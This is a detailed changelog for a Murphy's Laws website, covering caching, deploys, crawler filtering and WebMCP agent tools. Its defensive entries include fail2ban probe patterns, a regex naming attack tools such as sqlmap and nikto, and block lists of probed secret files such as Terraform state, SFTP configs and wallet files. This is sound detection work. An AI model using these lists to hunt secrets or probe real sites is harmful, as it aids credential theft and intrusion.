- Hid thirteen self-identifying crawlers from the daily report's suspicious user agents (ClueWeb, Barkrowler, ibou-search, Coc Coc, IAS, the Internet Archive's link checker, Chain of Sale, DuckAssistBot, Basis, Criteo, Qwant, Kakao and mwmbl) by adding them to `KNOWN_BOT_REGEX`. This only hides them; nothing is blocked. Taktikal-Scanner, the DTU favicon research scanner, KauaiBot, `h9p3r.fr bot` and the browser-like agents that fetch `/robots.txt` stay listed. Backend bumped to `2.3.125`; root to `2.6.319`.
- The cached Law of the Day now shows a vote or a moderator change at once. The first version of the cache revalidated only the law's status and `updated_at`, but `VoteService` changes only the `votes` table, so a visitor who had just voted got the pre-vote counts for up to 60 seconds (the web app refetches with `cache: 'no-cache'` after a vote and rejects an older response). `LawService` now has `invalidateLawOfTheDay()`, and `VoteService` (after any vote cast, changed or removed, on any law, since a corollary vote changes the payload too) and `AdminLawService` (after any successful update or split, which also covers corollaries, attributions, categories and annotations) call it through an optional `onChange` callback that `createApiServer` wires up. A change made by another process can still lag up to the 60-second limit unless it bumps the law's `updated_at`, which the per-hit lookup catches. The 60 seconds also stack with the response's `Cache-Control` minute (max-age counts from the response, with no `Age` header), so another viewer can see data up to about two minutes old; this and the lag are now stated in the code comment and in the entry below, which wrongly said the cache added nothing to the minute. A pick that exists but cannot be read now logs a warning with its id instead of looking like "no laws". `getLawOfTheDay`'s doc says the shared result is read-only. Tests: the real `VoteService` (vote, flip, remove, and a vote on another law all show at once), a new integration test that votes or moderates through the real routes and then calls `GET /api/v1/law-of-day`, `onChange` for votes, update and split, an edit and a rejection through the real `AdminLawService` (split into two tests), the unreadable pick cached for 5 seconds only with its warning, and the UTC date under a non-UTC `TZ`. The day-rollover test no longer asserts the pick (it depends on SQLite's real clock and would fail after a year). Backend bumped to `2.3.120`; root to `2.6.309`.
- Cached the Law of the Day in the API process so `GET /api/v1/law-of-day` stops doing the same work on every request. Each call ran the pick lookup and then the full `getLaw` read (attributions, vote counts, categories, corollaries with their votes, corollary parent, editorial note: about ten queries) for a law that is the same all day, which is the per-request cost behind the few HTTP 499s (nginx's code for a client that closed the connection before the reply) in the daily report; the cache only shortens the response, since the app never returns a 499. `LawService.getLawOfTheDay` now keeps the answer for the current UTC date for 60 seconds (the response's `Cache-Control` already allows a minute of its own, and the two stack, so a shared cache can show data up to about two minutes old). Each hit also does one primary-key lookup of the featured law's status and `updated_at`, so a moderator rejecting or editing it takes effect at once and a replacement is picked as before (the next entry adds explicit invalidation for votes and moderator writes). The date is compared on every call, so nothing from yesterday is served after 00:00 UTC, and an empty answer (no published law, or an unreadable pick) is kept for 5 seconds only. The embed card, feed and daily push use the same service method and benefit too. Response shape and headers are unchanged. `laws.service.test.ts` covers a hit, the 60-second expiry, a rejected or edited law, the day rollover and the empty answer. Backend bumped to `2.3.119`; root to `2.6.308`.
- Added four more crawlers to `KNOWN_BOT_REGEX` so the daily report's "Suspicious User Agents" section stops listing them: NikyBot (NikySearch), agentwebmap-bot (AgentWebMap), UnfragileBot (unfragile.ai) and Reflectionbot (Reflection AI). Each names itself and carries an info URL, and each fetched `/robots.txt` and ordinary pages; none names an attack tool. This only hides them from the report: none is blocked. Left in the report on purpose: `ModatScanner` (Modat), `SkillScan/1.0` and `FlowIQLabsBot` (its info URL is `/scanning-info`) all contain `scan`, so they always show, as does the Palo Alto Cortex Xpanse scanner; a Safari 8 on OS X 10.10 agent ending `(Gort)` (rotating AWS addresses, only `/robots.txt`) and a Chrome 154 on Windows agent (two Chinese addresses, `/robots.txt` with a referrer of itself) name no owner, so they stay listed as unknown. `log-analyzer.test.ts` has one new case per new entry and pins `ModatScanner` and `SkillScan` as listed, and `FlowIQLabsBot` (listed through its `/scanning-info` URL) with a known bot appended. Backend bumped to `2.3.118`; root to `2.6.307`.
- Added seven more crawlers to `KNOWN_BOT_REGEX` so the daily report's "Suspicious User Agents" section stops listing them: ElevenlabsCrawler
  (ElevenLabs), facebookexternalhit (Meta's link-preview fetcher), SERankingBacklinksBot, SiteAuditBot (Semrush's site auditor), SeznamBot,
  GenomeCrawlerd (Nokia) and SirdataBot. Each identifies itself, most with an info URL; none names an attack tool. This only hides them from the
  report: none is blocked. Left in the report on purpose: the Palo Alto Networks Cortex Xpanse scanner and `WP-Safe-Scanner/1.0` (both say
  `scan`, so they always show) and `TestUserAgent` (it matched the filter only because its request was for `/robots.txt`, and it is not a
  known crawler; facebookexternalhit reaches the report the same way but is Meta's documented fetcher, so it is hidden). `log-analyzer.test.ts` has one new case per new entry (facebookexternalhit's uses a `/robots.txt` request, the only way its User-Agent reaches the exclusion) and pins the two scanners as listed, also with a known bot appended. Backend bumped to `2.3.117`; root to `2.6.302`.
- Added nine more crawlers to `KNOWN_BOT_REGEX` so the daily report's "Suspicious User Agents" section stops listing them: CrolBot (cloro.dev),
  RiverBot, HNResearchCrawler, AIWebIndex, StartmeBot, ShapBot, proximic (comScore), yacybot (YaCy) and meta-webindexer (Meta). Each
  identifies itself, most with an info URL; none names an attack tool, and one that also did would still be listed. This only hides them from the
  report: none is blocked. The "(Gort)" Safari 8 User-Agent is left alone: it gives no contact or URL, so it is not a known bot. `log-analyzer.test.ts`
  has one new case per new entry. Backend bumped to `2.3.116`; root to `2.6.300`.
- Stopped pull requests that only change `shared/docs/**` from running the CodeQL `Analyze (java-kotlin)` and `Analyze (swift)` jobs
  (the Swift one needs a macOS runner and up to 90 minutes). The `changes` job's shared rules matched all of `shared/**`, but neither mobile
  build reads the guides in `shared/docs`. The rules now carry `!shared/docs/**`. A negated rule only excludes files with the `some-with-excludes`
  quantifier, which `dorny/paths-filter` v3 does not have, so the CodeQL `changes` job moves to `dorny/paths-filter@v4` (Node 24) and sets
  `predicate-quantifier: some-with-excludes`; the other workflows stay on v3 and list their shared paths explicitly. Pushes to `main` and the
  weekly schedule still run every analysis. A new case in `scripts/codeql-workflow.test.ts` pins the version, the quantifier and the exclusion. Root bumped to `2.6.296`.
- Made the `nginx-scanner` fail2ban jail count the junk requests that nginx answers with a 400. nginx rejects them while it parses the
  request, before the rules that return 444 run, so they only reached `access.log` and never counted as a strike. The filter now has
  a second `failregex` for a 400 on a request line almost no real client sends: the HTTP/2 preface (`PRI *`), binary or TLS bytes (a
  `\xNN` in the request line, except `\x22` and `\x5C`, which a hand-typed URL can hold), a line starting with `CONNECT`, `SSTP_`,
  `MGLNDD_` or `t3` and a digit (the WebLogic handshake), and an upper-case word with no path such as `GET`. Other 400s are left
  alone: a 400 for a normal `GET` (Censys), a malformed encoding in a real URL and the `..%2F` traversal probe. The pattern is
  anchored to the request line and tests for `\xNN` with a lookahead, so a long User-Agent cannot make fail2ban backtrack. Checked
  against the 55 production 400 lines of 2026-11-22: 47 count, the 8 that do not are the Censys and traversal ones. The jail now
  reads `access.log` as well as `scanner.log`, still with 5 strikes in 10 minutes, so only a source that keeps probing is banned.
  **Existing installs:** copy `filter.d-nginx-scanner.conf` and `jail.d-nginx-scanner.local` from `config/fail2ban/` again (keep your
  `ignoreip`), run `sudo fail2ban-regex /var/log/nginx/access.log /etc/fail2ban/filter.d/nginx-scanner.conf`, then
  `sudo fail2ban-client reload`; `fail2ban-client status nginx-scanner` must list both logs. The tests in `nginx-scanner-defense.test.ts`
  cover each probe kind, the lines that must not count, which pattern matches which line and a large-input timing guard. The monitoring
  and disaster-recovery guides check both logs. Web bumped to `3.4.147`; root to `2.6.295`.
- Made the daily report say whether an attack attempt got through. Every attack section (SQL injection, XSS, path traversal,
  command injection) and the report summary now state how many matching requests nginx answered with a 2xx or 3xx status, or
  that none was ("None answered with 2xx/3xx"). Before, a refused probe and a served one counted the same, so a real hit would have
  read like the four `/etc/passwd` probes of 22 November, which the production log shows nginx answered with 400. A 5xx counts as
  not served too (it can mean the payload broke something, so it still shows in the 5xx section). A 2xx or 3xx is not proof of a
  breach (the single-page app answers unknown paths with its index page, and a redirect is usually http to https) but it is the
  outcome worth a look: the email's Security summary row turns critical and names the count, and each finding lists the served
  lines. The text report lists up to five served requests as `status ip request` under the count, apart from its sample lines,
  which are the first matches of any status cut to 120 characters. `log-analyzer.sh --format json` adds
  `summary.servedAttackAttempts` and `served`/`servedSamples` per finding; `render-daily-report.ts` treats them as optional so an
  older installed analyzer still renders. New cases in `log-analyzer.test.ts`, `render-daily-report.test.ts` and
  `operational-email-rendering.test.ts` cover 2xx, 3xx, 4xx and 5xx answers, status boundaries, each category, a request in
  several categories, more than five served requests, another day's served request, the JSON report and the email rows.
  Backend bumped to `2.3.115`; root to `2.6.294`.
- Triaged the 404s of the 22 November 2026 daily report beyond its top 10. Probes for `/wallet.dat`, the Chinese CMS script pair
  `/Public/home/js/check.js` and `/static/admin/javascript/hetong.js`, `/session?aimGetProp=...`, the Gitea
  `/api/v1/repos/...` and the Casdoor `/api/get-logo-setting` are now dropped as scanner paths. FeedBurner's poll of
  `/rss/murphys-laws.rss` redirects to `/api/v1/feed.rss`, the feed the pages advertise. Left alone on purpose: MCP and
  `/.well-known` discovery crawls, app-link files, `/pendo.js`-style script guesses, Censys random paths, `/feed` and
  `/collections/all.atom` CMS guesses, bots asking for `/assets/assets/...` copies of real chunks, and `/)` and `/Dal`, whose
  source is unknown. Web bumped to `3.4.146`; root to `2.6.293`.
- Added ten crawlers to `KNOWN_BOT_REGEX` so the daily report's "Suspicious User Agents" section stops listing them: Bytespider
  (ByteDance's AI crawler), Sogou web spider, GeneralRetrievalBot, KamataBot, KeenableBot, ExaSearchBot, MCPCensus,
  PublisherRadar, remotejobsiq-bot and Findisebot. All identify themselves, most with a contact address or info URL; none names an
  attack tool, and one that also did would still be listed. Hiding Bytespider only hides it from this report: it is not blocked
  and `robots.txt` has no rule for it. `log-analyzer.test.ts` covers each new entry. Backend bumped to `2.3.114`; root to `2.6.292`.
- Moved the "MURPHY'S LAW OF THE DAY" section to the top of the daily status report: it is now the first section, directly below the at-a-glance summary, in both the HTML and plain-text emails. A new `render-daily-report.test.ts` case pins its position. Backend bumped to `2.3.113`; root to `2.6.291`.
- Made the daily report's "Suspicious User Agents" section skip well-known crawlers and monitors (Applebot, Googlebot, Bingbot,
  GPTBot, ClaudeBot, meta-externalagent, Amazonbot, PetalBot, MJ12bot, SentryUptimeBot, UptimeRobot and similar), whose User-Agents
  or info URLs carry `bot`, `crawler` or `spider` and so matched the generic filter although they are not hostile. Which requests
  are checked is unchanged (the whole log line is still matched against the generic filter); only the listed User-Agents change.
  Unknown bots are still listed, and so is any User-Agent that names `nikto`, `sqlmap`, `havij`, `acunetix` or `scan`, even
  when it also names a known bot (`KNOWN_BOT_REGEX` and `ATTACK_TOOL_REGEX` in `backend/scripts/log-analyzer.sh`). Both the text
  and JSON reports use one `suspicious_user_agents()` helper. A forged known-bot User-Agent without an attack-tool name is hidden
  too. New `log-analyzer.test.ts` cases cover every known-bot entry, upper and lower case, attack tools that also name a bot,
  keywords in the URL or referrer, and the JSON report, including an empty list. Backend bumped to `2.3.112`; root to `2.6.290`.
- Kept `pm2-root.service` attached to systemd across deploys: the deploy now stops the unit before it touches PM2 (an active unit would otherwise run `pm2 kill` while the deploy starts and saves the new process list), and after `pm2 save` kills the daemon that
  `pm2 update` relaunched outside systemd (a plain `systemctl restart` would skip the stop on the inactive unit and attach to that
  daemon) and starts the unit, whose `pm2 resurrect` launches a new daemon inside it from the saved list, only where the unit
  exists, so `systemctl is-active pm2-root` reads `active` after a deploy. If the unit does not start the list is resurrected
  without it, and the interpreter check that follows fails the deploy if the API is down. The disaster-recovery guide now installs nvm, Node (read from `.nvmrc`, so after
  the clone) and PM2 for root, links `/usr/local/bin/pm2` and runs `pm2 startup systemd -u root --hp /root`, instead of installing
  them for `ravidor`. A new `deploy-workflow.test.ts` case pins the order and the guide. `.claude/launch.json` now runs the dev
  servers with Node `22.20.0`, as production does. Both TODO items are closed. Root bumped to `2.6.287`.
- Made production run one Node and one PM2. `.nvmrc` moves from `22.16.0` to `22.20.0`, the version PM2 already ran the API with
  (`backend/ecosystem.config.cjs`), `/usr/bin/node` points at, root's nvm default resolves to and the `pm2-root.service` boot unit
  uses. Before, only the deploy shell and the cron jobs used `22.16.0`, which left two PM2 installs (7.0.4 and 6.0.13) and a
  "pm2 update" warning on every call. A new test (`backend/tests/node-version-alignment.test.ts`) fails when `.nvmrc`, the
  ecosystem `interpreter` and the PM2 path in `render-daily-report.ts` disagree. The comments and `DEPLOYMENT.md` no longer
  describe a 22.16/22.20 split and now document the hand-made `/usr/local/bin/pm2` symlink (the "Verified server facts" intro
  is dated for the 2026-11-20 update); `TODO.md` tracks the deploy's
  `pm2 update` leaving `pm2-root.service` inactive and narrows the disaster-recovery item. Backend bumped to `2.3.110`; root to
  `2.6.286`.

### Security
- Switched HTTP/2 off on both TLS listeners of `nginx.conf`, and of `backend/config/nginx-murphys-laws-enhanced.conf`, which also
  loses `http2_push_preload`. Two critical nginx flaws were disclosed on 2026-11-18: CVE-2026-123007 (heap overflow in HTTP/2 flow
  control, public exploit; nginx 1.9.5 and later) and CVE-2026-123633 (use-after-free when proxying; 1.19.7 and later). Both need
  HTTP/2 enabled.
- Production runs Ubuntu's nginx 1.24.0 on 24.04, inside both ranges, and Ubuntu has not shipped a fix. The upstream fixes are
  1.30.7 and 1.31.9.
- The deploy tests the file with `nginx -t` and reloads nginx, so merging applied the change. `TODO.md` tracks turning HTTP/2 back
  on once a patched build is installed. The nginx test now asserts the opposite of before: no `http2` on any listen. Web bumped to
  `3.4.143`; backend to `2.3.109`; root to `2.6.284`.
- Tightened that test: it ignores trailing `# ...` comments, treats `[::]:443` listens as TLS blocks in `nginx.conf`, and also
  checks the backend sample config. `DEPLOYMENT.md` notes that old workers can briefly outlive a reload (the server sets no
  `worker_shutdown_timeout`). Web bumped to `3.4.144`; root to `2.6.285`.

### Changed
- Redirected the long policy slugs from the 404 report of 20 November 2026 (after 05:00 UTC): `/privacy-policy` and
  `/privacy-policy.html` go to `/privacy`, `/terms-of-service` and `/terms-of-service.html` to `/terms`. One policy-page check from a
  Google Cloud address asked for all four at once; the targets are in the footer and the sitemap. Left alone on purpose: the Meta
  crawler's oEmbed request for the nonexistent law 2373, which the open `TODO.md` item on ids with no law already tracks. Web bumped
  to `3.4.142`; root to `2.6.283`.
- Cleaned up the 404 report of 20 November 2026 (35 paths, 37 requests). `/swagger.json` now redirects to `/openapi.json` (the
  OpenAPI file the build writes and `llms.txt` links). The appliance, CMS and login-page sweeps (`/zabbix`, `/sitecore`, `/partymgr`,
  `/identity`, `/global-protect`, `/jasperserver*`, `/webfig`, `/webclient`, `/console`, `/login.do`, `/showLogin.cc`,
  `/internal_forms_authentication`, `/Web/Auth`, `/sugar_version.json`, `/ssi.cgi/...`, two stray script files and the ffuf
  `hyper.Index/config` guesses) go to the scanner map, root-anchored; the `pathscan` and ffuf (`Fuzz Faster U Fool`) user agents join
  the scanner agent pattern. `/identity-theft`, `/law/identity`, `?q=console` and `/index.htm` still pass. Left alone on purpose: the
  Infrawatch and httpx MCP probes (`/mcp`, `/sse`, `/api/mcp`), bingbot's `/Dal`, one `/subscription/confirm?kzlan=` request (a real
  route that answers 404 without a token), and random-name and jQuery guesses (`/z0birx_fvk_`, `/p6cS`, `/aab8`, `/aab9`, `/ZsJF`,
  `/jquery-3.3.x.slim.min.js`) that no safe pattern can match. Web bumped to `3.4.141`; root to `2.6.282`.
- Dropped the VICIdial call-centre dialer probes from the 404 report: `/vicidial`, `/agc`, `/RECORDINGS` and `/RECORDINGS/MP3` (one
  sweep from a DigitalOcean address) now go to the scanner map, root-anchored. `/law/vicidial-tips`, `/recordings-tips`, `/agcx` and
  query strings such as `?q=recordings` still pass. Left alone on purpose: the `/sse` and `POST /mcp` MCP probes (the server is
  stdio-only), `/anthropic.json`, `/app-ads.txt` (the apps carry no ads), and the two `/murphy/` 410s (`/murphy/links.html` and a
  GPTBot request for a literal `/murphy/m...echnology.html`), which the `/murphy/` 410 already covers. Tracked in `TODO.md`: ids such as law 929 and 1920 serve a page while the
  API and oEmbed answer 404. Web bumped to `3.4.140`;
  root to `2.6.281`.
- Cleared the pre-push production audit (GHSA-fc5q-39xc-vjpf, a `picomatch` ReDoS, no patched release exists): `typescript-eslint` is
  lint-only, so it moved from backend `dependencies` to `devDependencies`, and the full audit has a reviewed exception for the
  advisory (expires 2026-12-18) in place of the expired `braces` one. Backend bumped to `2.3.108`; root to `2.6.280`.
- Dropped Django `manage.py` (`/manage.py`, `/static../manage.py`) and credentials-sweep probes (`/config.example.json`, `/IAM.json`)
  from the 404 report: they go to the scanner map. The config pattern now also takes `.example`, `.sample` and `.dist` copies, and
  `iam.json` joins the root-anchored credential names. `/law/manage.py-tips`, `/law/iam.json` and query strings still pass.
  Left alone on purpose: the Infrawatch MCP discovery probes (`/sse`, `/mcp`, `/api/mcp`), the Meta crawler's oEmbed request for the
  nonexistent law 2368, stale `/assets/assets/_commonjsHelpers-*.js` requests and `/Pole.json`. Web bumped to `3.4.139`; root to `2.6.280`.
- Dropped the SonicWall SSL-VPN, static login-page and control-panel login probes from the 404 report: `/sonicui/7/sslvpn-portal`,
  `/sslvpnLogin.html`, `/auth.html`, `/auth1.html` and `/cp/login` (one sweep from DigitalOcean addresses) now go to the scanner map.
  `/law/auth.html`, `/law/cp/login` and query strings such as `?q=auth.html` still pass. Web bumped to `3.4.138`; root to `2.6.279`.
- Dropped `/sftp-config.json`, `/terraform.tfstate`, `/terraform.tfstate.backup` and `/terraform.tfvars` probes from the 404
  report: a secrets sweep (Sublime SFTP config and Terraform state files) that the site never publishes now goes to the scanner
  map. Real URLs such as `/law/terraform.tfstate-tips` and query strings still pass. Web bumped to `3.4.137`; root to `2.6.278`.
- Fixed a Sentry error from a TikTok in-app browser (Chrome 75 WebView): `n.at is not a function` thrown by `marked`
  on `/examples`. `Array.prototype.at` needs Chrome 92, and a browser that can load ES modules gets the modern bundle,
  which has no built-in polyfills (the legacy plugin only covers browsers without module support), so the page kept its static
  shell. `installLegacyPolyfills` now also defines `Array.prototype.at` and `String.prototype.at` when missing, with tests.
  Web bumped to `3.4.136`; root to `2.6.277`.
- Removed a leftover `>>>>>>> Stashed changes` line from this file, between two entries in the 2.6.136 section; it came in
  with the PM2 log-name entry. Root bumped to `2.6.270`.
- Stopped the deploy from printing "Errors detected in logs" after every healthy release (issue #349). What was wrong:
  the deploy piped `pm2 logs murphys-api --lines 20 --nostream` into `grep -i "error\|module.*version"`, and PM2 prints
  a header before the lines of each log file, so the header of the error log
  (`/root/murphys-laws/backend/logs/api-error-1.log last 20 lines:`) matched on the word "error" in a file name, while the
  last 20 lines held no error. The check is now `backend/scripts/check-pm2-health.sh`, which skips the banner and the
  headers and still looks for `error` and `module.*version` (the native module mismatch of
  `shared/docs/PREVENTING-502-ERRORS.md`) in the log lines. It also skips a log file that was not written to since the
  restart: the deploy touches `backend/logs/.pm2-restart` just before `pm2 start`, and a file older than it holds only
  output of earlier runs (a tie counts as written after the restart, so a startup crash is never skipped; PM2 does not
  timestamp the lines here, so the lines of a file that was written to are still the last 20, which may include older ones). It
  only warns, as before; neither a failure of the script nor of the `touch` can fail the deploy, and each prints a
  WARNING instead of passing unnoticed. A header of an unexpected shape cannot make it skip the next file. `backend/tests/scripts/check-pm2-health.test.ts` runs it over sample `pm2 logs` output (a healthy deploy prints
  nothing; an error written after the restart still warns) and `scripts/deploy-workflow.test.ts` checks the wiring. The
  deploy script is 20 characters shorter (14,927, from 14,947). Why `backend/logs` holds over a hundred numbered
  `api-error-N.log` files was not confirmed: the lead is that `backend/ecosystem.config.cjs` sets `error_file` and `out_file` without `merge_logs`, so PM2
  adds the process id to the names, and the deploy runs `pm2 delete all` and `pm2 start`; the ecosystem file is unchanged.
  Backend bumped to `2.3.101`; root to `2.6.266`.
- The health monitor now runs a check that could not run again, twice and 45 seconds apart, before it emails "Health
  Check Could Not Run". What was wrong: the 2026-11-13 07:40 UTC mail (`Cannot find package .../dotenv/index.js`) was not
  a broken install. The deploy of 07:37 UTC was inside `npm ci`, which empties `backend/node_modules` for about 20 to 60
  seconds (07:39:59 to 07:40:18 that time; longer if `npm ci` itself is retried), and the 5-minute monitor run at 07:40:01 started the check in that window.
  The site was healthy, the runs at 07:35 and 07:45 passed, and `node_modules` is intact; the monitor log shows three
  such mails since 2026-11-08, each one a deploy collision. Besides the noise, the 6-hour cooldown per exit code meant a
  collision mail could silence a real broken-install mail sent within the next 6 hours. Now `health-monitor.sh` waits
  and runs the check again when it could not run (exit 2, an invalid alert recipient, is not retried); the last attempt
  decides the outcome, so a run that then works is healthy, one that finds an outage is counted as one, and one that
  still cannot run mails once, with that attempt's output (the output of the earlier attempts is kept in the monitor
  log). A retry can land while the same deploy restarts the API and send "Health Check Failed (1/3)" instead; the next
  healthy run clears it. The worst case (three runs of 120 s and two pauses) stays
  under the 15 minute lock timeout; a run past the 5-minute interval makes the next cron run skip itself. `deploy.yml`
  is untouched (it is near GitHub's expression length limit). Tests cover a transient failure, two, a persistent one,
  exit 2, and an outage found on the retry. Backend bumped to `2.3.100`; root to `2.6.262`.
- The deploy step's script has room to grow again (issue #350). It holds `${{ secrets[...] }}` expressions, so GitHub
  compiles the whole script into one expression and refuses a workflow whose expression is over 21,000 characters; the
  script was at 19,765. Two self-contained blocks moved from `.github/workflows/deploy.yml` into scripts that the deploy
  already uploads and syncs, like `install-law-of-day-cron.sh`: `backend/scripts/install-maintenance-scripts.sh` (the
  copies of the monitoring and report scripts into `/usr/local/bin`, with the example configuration files) and
  `backend/scripts/remove-scanner-cron.sh` (the removal of the standalone vulnerability scanner line from root's
  crontab). The deploy output, the `==> ...` markers, the order and the exit statuses are the same (except that a failure a script
  does not handle itself names a line of that script, with its file name, not of the deploy script): the deploy still
  prints the marker of the crontab cleanup itself, passes the exit status of the maintenance installer on (a failed copy
  of a script that must not go stale still fails the deploy), and treats a cleanup that cannot run as a warning, as it
  treated every problem of that block before. A release without `install-maintenance-scripts.sh` is now refused before
  the live site is touched, like one without a monitoring script. The crontab tests of `scripts/deploy-workflow.test.ts`
  run the real script through the deploy's call, with every assertion kept, the installer has its own tests, and the
  backend's deploy-wiring tests read the installer where they read the workflow's copies. The
  deploy script is now about 15,000 characters. The test that fails above 20,000 characters stays, and a second one
  prints a warning, in its output and in the job summary of the run, without failing, above 18,000. Secrets still
  reach `backend/.env` the way they did. Backend bumped to `2.3.99`; root to `2.6.261`.
- Registered the site for the WebMCP origin trial: `web/index.html` now carries the `origin-trial` token for
  `https://murphys-laws.com` (first-party, subdomains included), so Chrome 149 and later offer the WebMCP tools without the
  `enable-webmcp-testing` flag. The token expires on 2027-03-30. `origin-trial-token.test.ts` reads it, fails if it is
  not a first-party WebMCP token for that origin (subdomains included), warns from 45 days before it expires and fails
  below 7 days, so the tools do not vanish unnoticed. The renewal is in `TODO.md`.
  Web bumped to `3.4.133`; root to `2.6.269`.
- The WebMCP `search_laws` tool now refuses while the signup or submit-a-law form holds input the visitor typed (a text
  field or text area with text, a ticked box or a changed choice), because opening the results leaves the page and those
  forms keep no draft. It returns an error telling the agent to ask the visitor first. Search forms (`role="search"`)
  are ignored, since their text is only a query. Web bumped to `3.4.131`; root to `2.6.265`.
- The site now offers WebMCP tools to browser agents, so an agent can search, filter, calculate and draft a submission
  without scraping the page. WebMCP is Chrome's origin-trial API (`document.modelContext.registerTool`, the imperative
  form: the declarative `toolname` attributes only work on `<form>` elements and several of these controls are not one).
  Browsers without it are unaffected: every call is a no-op there. `web/src/utils/webmcp.ts` registers a tool for a view
  and returns the function that removes it; it keeps one registration per tool name (a view that re-renders replaces its
  own tool instead of leaving one bound to markup that is gone), and a rejected or throwing registration is a
  `console.warn`, never an error for the visitor. `web/src/utils/webmcp-tools.ts` defines the tools, and each view removes
  its tools through the router's `cleanup` hook when the page is left (the category page does it itself, because its
  search component is created after a request and the router only collects cleanups present when a view returns, and
  it builds no search component once the visitor has left, so a late answer cannot replace the next page's tool):
  - `search_laws` (read-only): fills the header search form and submits it, so the same handler, tracking and navigation
    run as for a visitor. The header is on every page, so it is the one place this tool is offered from.
  - `filter_laws` (read-only): runs the advanced search on Browse and the category pages with a category id and/or a
    submitter, optionally with a keyword. It shows those filters in the form first (clearing the controls it did not
    set) and then calls the same `onSearch` the Search button calls, so the form always matches the results and a later
    click on Search does not drop the tool's keyword or category.
  - `calculate_sods_law` and `calculate_buttered_toast` (read-only, pure calculations): return the calculator's result
    for the values given and never move the page's sliders. The first is offered by the home page widget and the full
    Sod's Law page, the second by the full Buttered Toast page. The two formulas and their result bands now live in
    `web/src/utils/sods-law.ts` and `web/src/utils/buttered-toast.ts`, shared by the sliders and the tools, so the
    widget and the full pages can no longer drift apart (same numbers, bands and wording as before; the home widget and
    the Sod's Law page each had their own copy). The unused `buttered-toast-calculator-simple` component keeps its own copy.
  - `subscribe_daily_email`: enters an address in the Law of the Day signup form and focuses Subscribe, but does not
    submit, because submitting sends an email to that address; a missing or invalid address is rejected without touching
    the field, and an address the visitor already typed is never overwritten.
  - `draft_law_submission`: fills the submit-a-law form (text, and optionally title, category and author) and fires the
    form's own `input` and `change` events, so its validation and duplicate check run. It never ticks the CC0
    public-domain release or presses Submit, which stay with the visitor, and it refuses to overwrite anything the
    visitor already entered (text, title, author or a chosen category). Corollaries and the email field are not offered.
  Search and filter submit one tick after the tool returns, so the router's cleanup cannot remove the tool in the middle
  of its own call. Not covered: the search form on the empty favorites page, which does not search yet (it stores the
  query in `sessionStorage` under `searchQuery`, which nothing reads, and Browse takes the query from the URL, so a
  visitor lands on the unfiltered archive), the vote and bookmark buttons (an agent-callable vote would invite
  ballot-stuffing) and the admin moderation page. The origin-trial token is not part of this change, so the tools only
  appear in Chrome with the `enable-webmcp-testing` flag until one is registered. New tests: `webmcp.test.ts`,
  `webmcp-views.test.ts` and `calculator-scoring.test.ts`. Web bumped to `3.4.130`; root to `2.6.264`.
- Documented that the production cron ignores `CRON_TZ=UTC` (issue #351). The server's cron is the Debian and Ubuntu
  `cron` package (`3.0pl1-184ubuntu2`, not cronie), whose `crontab(5)` documents only `TZ` and whose changelog carries a
  `No-multiple-timezones.patch`, so the Law of the Day job runs in the server's time zone, which is `Etc/UTC` (documentary
  evidence; no test job was run). The `CRON_TZ=UTC` line stays in `backend/config/cron.d/murphys-laws-law-of-day` (harmless,
  and cronie honors it), but the comments in that file and in `backend/scripts/install-law-of-day-cron.sh`, the installer's
  warning for a server that is not in UTC, and `shared/docs/DEPLOYMENT.md` now say plainly that the line is ignored, and
  that the warning is printed at deploy time only and compares the current UTC offset. The installer's comments also say
  that on the server `/usr/bin/node` is a symlink to nvm `v22.20.0` (the node PM2 runs) while the job runs the deploy's
  `v22.16.0`, which both deploy paths pass as `LAW_OF_DAY_NODE_BIN` (same major version, so the installer's checks would
  accept either). `DEPLOYMENT.md` gains a "Verified server facts" section (the nginx symlink, the time zone, the cron
  flavour and the node paths, checked read-only on 2026-11-13). The only code change is the wording of the installer's
  warning. Backend bumped to `2.3.98`; root to `2.6.260`.
- The home page now reports a Law of the Day that fails to load, and checks what the API sends (issue #347). What was
  wrong: `fetchAndRender()` in `web/src/views/home.ts` ended in a `.catch` that showed the error state and told nobody,
  so a broken `/api/v1/law-of-day` stayed invisible until a visitor complained; the same `.catch` also caught an
  exception thrown while showing the law and presented it as "could not be loaded", with no trace; and the only check of
  the answer was that it had a first item, so a law without an `id` or a `text` went straight to the renderer and the
  export content. What changed: `requestLawOfTheDay` (`web/src/utils/api.ts`) now checks the law once, where the answer
  arrives (an integer `id` above 0 and a text with something in it, the two fields the renderer and the export need; the
  inline script in `index.html` applies the same rule to the early request's answer, where it used to accept any truthy
  `id`), and throws a `LawOfTheDayShapeError` whose `reason` is `shape`; `fetchAPI` throws an `ApiStatusError` that carries the
  HTTP status (its message is unchanged). The home view handles the request and the rendering separately: a request
  that failed is reported with `reportLawOfTheDayFailure` (a Sentry message such as `Law of the Day failed to load: 503`
  or `...: shape`, with the reason and the detail as context), and an exception while showing the law is reported with
  `Sentry.captureException` (`stage: render`). Failures that are expected on a bad connection (timeout, abort, network,
  and any failure while the browser is offline) are only a breadcrumb, as for the early request. Error events are not
  sampled, so the page sends at most one Law of the Day event per page load, shared with the early request's report:
  later failures, retries included, leave a breadcrumb only. Sentry's `beforeSend` in `main.ts` only filters by message
  and stack, so the limit is decided where the event is sent. The error state and its retry button are unchanged. A
  response without a law (`{ "law": null }`) used to show "no daily law available"; it is now the error state with the
  retry button, like the 404 the API sends when no law is published. The comment above `fetchLawOfTheDay()` now lists
  the whole selection rule of `LawService.selectLawOfTheDay` (published laws only, no corollary of a published law,
  the 365-day rule and its fallback, and a pick already recorded for the day is kept), which is the second part of issue
  #356. New tests: `home-law-of-day-failures.test.ts` (failure status, malformed payloads, transient failures, offline, a
  render exception, one event per page load, the retry). Web bumped to `3.4.128`; root to `2.6.258`.
- The "Browse Murphy's Laws by Category" page (`/categories`) is redesigned (issue #346). What was wrong: the page nested
  one `.categories-grid` inside another, so the seven category groups were laid out as columns of a three-column grid
  (a ragged 3 + 3 + 1 arrangement, "Specialized" alone in a column with 22 cards) and the page was 8,218 px tall at
  1440 px; the links took the browser's default link look (blue, underlined, the colour of the card's `<a>`) so the
  title, the description and the count were all underlined; an unscoped selector in `theme.css`
  (`.category-card--rich` in the `[data-contrast="more"]` blocks, outside any theme or contrast scope) forced a 2 px
  black border on every card in every mode; the card's dark background used `--dark-bg-secondary`, a token that does
  not exist; the footers of cards in a row did not line up; and the pre-rendered page used different markup (centered
  heading, no descriptions, no arrow) from the app. What changed: the groups now stack full width, each with a heading,
  its description and a rule, over its own grid of equal-height cards (`repeat(auto-fill, minmax(min(100%, 18rem), 1fr))`,
